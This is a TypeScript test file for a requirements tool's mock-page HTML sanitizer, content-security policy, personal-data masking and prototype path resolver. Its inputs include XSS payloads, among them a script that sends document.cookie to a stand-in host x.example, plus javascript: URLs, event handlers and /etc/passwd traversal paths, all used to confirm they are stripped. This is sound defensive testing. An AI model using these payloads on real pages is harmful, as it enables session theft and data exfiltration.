import { createHash } from 'node:crypto'
import { MOCK_HTML_MAX_BYTES, MOCK_RUNTIME } from '@yoda/shared'
import { describe, expect, it } from 'vitest'
import { maskMockData, MOCK_CSP, MOCK_RUNTIME_HASH, mockDataProblems, mockDocument, sanitizeMockHtml, storedMock, thaiIdValid } from '../src/workspace/mock.js'
import { inlinePrototypePage, protoPath } from '../src/workspace/screens.js'

/**
 * The mock screens' pages (1.91.0, requirements workspace §4.3): what the AI (or a runner's prototype) writes is
 * sanitized on the way in and again on the way out, then wrapped with a CSP that lets nothing load or connect and only
 * Yoda's own script run. These are the XSS and exfiltration cases the security review asked for.
 */
const page = (body: string, head = '') => storedMock(sanitizeMockHtml(`<!doctype html><html><head>${head}</head><body>${body}</body></html>`))
const bodyOf = (stored: string) => stored.slice(stored.indexOf('<body>') + 6, stored.lastIndexOf('</body>'))

describe('mock page sanitizer', () => {
  it('drops every script, handler and script URL', () => {
    const out = page(
      [
        '<script>fetch("https://x.example/?c="+document.cookie)</script>',
        '<img src="x" onerror="alert(1)">',
        '<a href="javascript:alert(1)">a</a>',
        '<a href="  JaVaScRiPt:alert(1)">b</a>',
        '<button onclick="alert(1)" formaction="https://x.example">c</button>',
        '<svg><script>alert(1)</script><a xlink:href="javascript:alert(1)"><text>t</text></a><animate attributeName="href" to="javascript:alert(1)"/></svg>',
        '<math><mi xlink:href="javascript:alert(1)">m</mi></math>',
        '<iframe src="https://x.example"></iframe><object data="x"></object><embed src="x">',
        '<form action="https://x.example"><input name="q" formaction="https://x.example"></form>',
        '<meta http-equiv="refresh" content="0;url=https://x.example">',
        '<base href="https://x.example/">',
        '<link rel="stylesheet" href="https://x.example/a.css">',
        '<template><script>alert(1)</script></template>',
        '<noscript><img src=x onerror=alert(1)></noscript>',
      ].join(''),
    )
    const lower = out.toLowerCase()
    for (const bad of ['<script', 'onerror', 'onclick', 'javascript:', '<iframe', '<object', '<embed', 'formaction', 'http-equiv', '<base', '<link', 'x.example', '<animate', '<template', '<noscript']) {
      expect(lower, bad).not.toContain(bad)
    }
  })

  it('keeps no outside URL: images only as data: pictures, CSS without imports, fonts or outside url()', () => {
    const out = page(
      '<img src="https://x.example/p.png"><img src="//x.example/p.png"><img src="data:image/png;base64,iVBORw0KGgo="><img srcset="https://x.example/a.png 2x">' +
        '<div style="background:url(https://x.example/a.png)">a</div><div style="background-image:url(&quot;https://x.example/b&quot;)">b</div>' +
        '<div style="background:url(\\68 ttps://x.example/c)">c</div><video poster="https://x.example/v.png"></video><audio src="https://x.example/a.mp3"></audio>',
      '<style>@import url(https://x.example/a.css); @font-face{font-family:x;src:url(https://x.example/f.woff)} .a{background:image-set("https://x.example/i.png" 1x)} .b{background:url(data:image/png;base64,AAAA)} .c::before{content:"ขั้นตอน: 1"}</style>',
    )
    expect(out).not.toContain('x.example')
    expect(out).not.toContain('@import')
    expect(out).not.toContain('@font-face')
    expect(out).toContain('data:image/png;base64,iVBORw0KGgo=')
    expect(out).toContain('url(data:image/png;base64,AAAA)')
    // Text in CSS stays.
    expect(out).toContain('content:"ขั้นตอน: 1"')
  })

  it('keeps the page: layout, forms as pictures, states and click-through', () => {
    const out = page('<header class="top"><h1>นัดของฉัน</h1></header><div data-state="list empty" data-goto="S-2"><button type="button">เลื่อนนัด</button><input type="date" value="2027-01-12"><select><option>a</option></select></div>')
    expect(bodyOf(out)).toContain('data-state="list empty"')
    expect(bodyOf(out)).toContain('data-goto="S-2"')
    expect(bodyOf(out)).toContain('<input type="date" value="2027-01-12">')
    // A goto that is not a screen key is dropped.
    expect(page('<div data-goto="javascript:alert(1)">x</div>')).not.toContain('data-goto')
  })

  it('sanitizing twice changes nothing (the page is cleaned again on the way out)', () => {
    const once = page('<div style="color:red" data-state="a"><b>x</b><img src="data:image/png;base64,AAAA" alt="a"></div>', '<style>.a{color:red}</style>')
    expect(storedMock(sanitizeMockHtml(once))).toBe(once)
  })

  it('refuses a page over the size cap', () => {
    expect(() => page('x'.repeat(MOCK_HTML_MAX_BYTES + 10))).toThrow('mock_too_large')
  })
})

describe('the frame document', () => {
  it('puts the CSP first, allows only the runtime by hash and nothing to load or connect', () => {
    expect(MOCK_RUNTIME_HASH).toBe(`sha256-${createHash('sha256').update(MOCK_RUNTIME, 'utf8').digest('base64')}`)
    for (const d of ["default-src 'none'", `script-src '${MOCK_RUNTIME_HASH}'`, "connect-src 'none'", 'img-src data:', "form-action 'none'", "base-uri 'none'", "frame-src 'none'"]) expect(MOCK_CSP).toContain(d)
    expect(MOCK_CSP).not.toContain('unsafe-eval')
    expect(MOCK_CSP).not.toMatch(/script-src[^;]*unsafe-inline/)
    const doc = mockDocument(page('<p>x</p>'), { state: 'list"><script>alert(1)</script>' })
    const head = doc.slice(0, doc.indexOf('<meta charset'))
    expect(head).toContain('<meta http-equiv="Content-Security-Policy"')
    expect(head.indexOf('Content-Security-Policy')).toBeLessThan(200)
    // One script: Yoda's, last in the body.
    expect(doc.match(/<script>/g)).toHaveLength(1)
    expect(doc).toContain(`<script>${MOCK_RUNTIME}</script></body></html>`)
    // The state is a bare id.
    expect(doc).toContain('data-yoda-state="listscriptalert1script"')
  })

  it('re-sanitizes a stored page edited in the database', () => {
    const doc = mockDocument('<html><head><script>alert(1)</script></head><body><img src=x onerror=alert(1)><p>ok</p></body></html>')
    expect(doc.match(/<script>/g)).toHaveLength(1)
    expect(doc).not.toContain('onerror')
    expect(doc).toContain('<p>ok</p>')
  })
})

describe('made-up data in a page', () => {
  it("knows a Thai national id's check digit", () => {
    expect(thaiIdValid('1101700207366')).toBe(true)
    expect(thaiIdValid('1101700207367')).toBe(false)
  })

  it('finds ids, hospital numbers and the project people’s contacts; masks them', () => {
    const html = page('<p>เลขบัตร 1-1017-00207-36-6 HN 6512345 โทร 081-234-5678 อีเมล somchai@hospital.example หมายเลข 1101700207367</p>')
    const problems = mockDataProblems(html, { emails: ['somchai@hospital.example'], phones: ['0812345678'] })
    expect(problems.map((p) => p.kind).sort()).toEqual(['email', 'hospital_number', 'national_id', 'phone'])
    const masked = maskMockData(html, problems)
    expect(mockDataProblems(masked, { emails: ['somchai@hospital.example'], phones: ['0812345678'] })).toEqual([])
    // A number whose check digit fails is not a national id.
    expect(masked).toContain('1101700207367')
  })
})

describe("a runner's prototype as a stored page", () => {
  it('resolves only paths inside the prototype', () => {
    expect(protoPath('prototype/pages/a.html', '../img/x.png')).toBe('prototype/img/x.png')
    expect(protoPath('prototype/a.html', 'https://x.example/a.png')).toBeNull()
    expect(protoPath('prototype/a.html', '//x.example/a.png')).toBeNull()
    expect(protoPath('prototype/a.html', '/etc/passwd')).toBeNull()
    expect(protoPath('prototype/a.html', '../../../../etc/passwd')).toBeNull()
  })

  it('inlines its own CSS and pictures, and nothing from outside', () => {
    const enc = (s: string) => new TextEncoder().encode(s)
    const files = new Map<string, Uint8Array>([
      ['prototype/index.html', enc('<html><head><link rel="stylesheet" href="app.css"><link rel="stylesheet" href="https://x.example/a.css"><script src="app.js"></script></head><body><img src="img/a.png"><img src="https://x.example/b.png"></body></html>')],
      ['prototype/app.css', enc('.a{color:red}')],
      ['prototype/app.js', enc('fetch("https://x.example")')],
      ['prototype/img/a.png', new Uint8Array([0x89, 0x50, 0x4e, 0x47])],
    ])
    const stored = storedMock(sanitizeMockHtml(inlinePrototypePage(files, 'prototype/index.html')))
    expect(stored).toContain('.a{color:red}')
    expect(stored).toContain('src="data:image/png;base64,')
    expect(stored).not.toContain('x.example')
    expect(stored).not.toContain('<script')
  })
})
